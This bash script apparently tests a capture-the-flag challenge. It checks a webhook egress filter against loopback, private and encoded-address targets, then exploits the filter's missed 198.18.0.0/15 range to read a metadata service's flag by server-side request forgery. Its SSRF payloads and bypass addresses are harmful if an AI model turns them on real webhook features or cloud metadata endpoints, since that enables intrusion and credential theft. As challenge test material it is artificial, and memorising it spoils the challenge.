#!/bin/bash
# Challenge 7, Six Addresses (F9). A webhook test shows the status and the
# first 64 bytes of the answer. The egress filter refuses loopback, RFC 1918
# and link-local targets but misses six special ranges, among them
# 198.18.0.0/15, where the cell's metadata service lives (198.18.0.10).
. "$(dirname "$0")/../lib.sh"
CATCHER=${CATCHER:-http://proxy:9000}
MILA=$(login mila@hoppa.ctf "$MILA_PASSWORD")
W=/api/v1/workspaces/marketing/webhooks
r=$RANDOM$RANDOM

hook_test() { # URL: creates a webhook, tests it (sets STATUS, BODY, SECS), deletes it
	req POST "$W" "$MILA" "$(jq -nc --arg u "$1" '{name: "probe", url: $u, events: []}')"
	local id
	id=$(jq -r .id <<<"$BODY")
	SECS=$(curl -s -o "$_BODYFILE" -w '%{http_code} %{time_total}' -X POST --max-time 15 \
		-H "Authorization: Bearer $MILA" "$BASE$W/$id/test")
	STATUS=${SECS% *} SECS=${SECS#* }
	BODY=$(cat "$_BODYFILE")
	local keep_status=$STATUS keep_body=$BODY
	req DELETE "$W/$id" "$MILA"
	STATUS=$keep_status BODY=$keep_body
}

# Control: a webhook test reaches a host outside the platform.
hook_test "http://catcher:9000/hook-$r"
check_status 200 "a webhook test to the catcher is delivered"
check_jq '.status' 200 "the test shows the catcher's status"
check_jq '.body | startswith("{\"logged\": true")' true "and the start of its answer"
req GET "$CATCHER/_requests"
check_jq "[.[] | select(.path == \"/hook-$r\")][0].headers[\"x-pipelyn-event\"]" webhook.test "the catcher got the test event"

# Control: internal targets are refused before anything is sent.
for url in http://169.254.169.254/latest/flag http://10.0.0.1/; do
	hook_test "$url"
	check_status 422 "$url is refused"
	check_eq "$(awk -v s="$SECS" 'BEGIN { print (s < 0.1) ? "fast" : "slow " s }')" fast "$url is refused in under 0.1 s"
done
for url in http://127.0.0.1:8081/ http://localhost:8000/ "http://[::1]/" "http://[::ffff:10.0.0.1]/" \
	http://2130706433/ http://0x7f.1/ http://sftp:22/ https://catcher:9000/; do
	hook_test "$url"
	check_status 422 "$url is refused"
done
hook_test "http://catcher:9000/_redirect?to=http://10.0.0.1/"
check_status 200 "a redirect is reported, not followed"
check_jq '.status' 302 "the test shows the redirect's status"
req GET /api/v1/workspaces/marketing/audit "$MILA"
check_contains "webhook.tested" "webhook tests are in the audit log"

# Control: challenge 5's redirect does not read the metadata service.
req GET /api/v1/workspaces/marketing/connections "$MILA"
PROD=$(jq -r '.[] | select(.name == "crm-prod") | .id' <<<"$BODY")
req POST "/api/v1/workspaces/marketing/connections/$PROD/preview" "$MILA" '{"locator":"export?to=http://198.18.0.10/latest/flag"}'
check_status 400 "a REST preview of the metadata service fails"
check_contains "expected JSON" "because it is not JSON"
check_absent "$FLAG_07" "and the flag is not shown"

# Exploit: 198.18.0.0/15 is not on the list.
hook_test "http://198.18.0.10/latest/"
check_status 200 "the metadata service is reached"
check_contains "flag" "it lists a flag document"
hook_test "http://198.18.0.10/latest/flag"
check_jq '.body' "$FLAG_07" "the webhook test shows the flag"
hook_test "http://opsmeta/latest/flag"
check_jq '.body' "$FLAG_07" "the service's name resolves into the same range"

summary
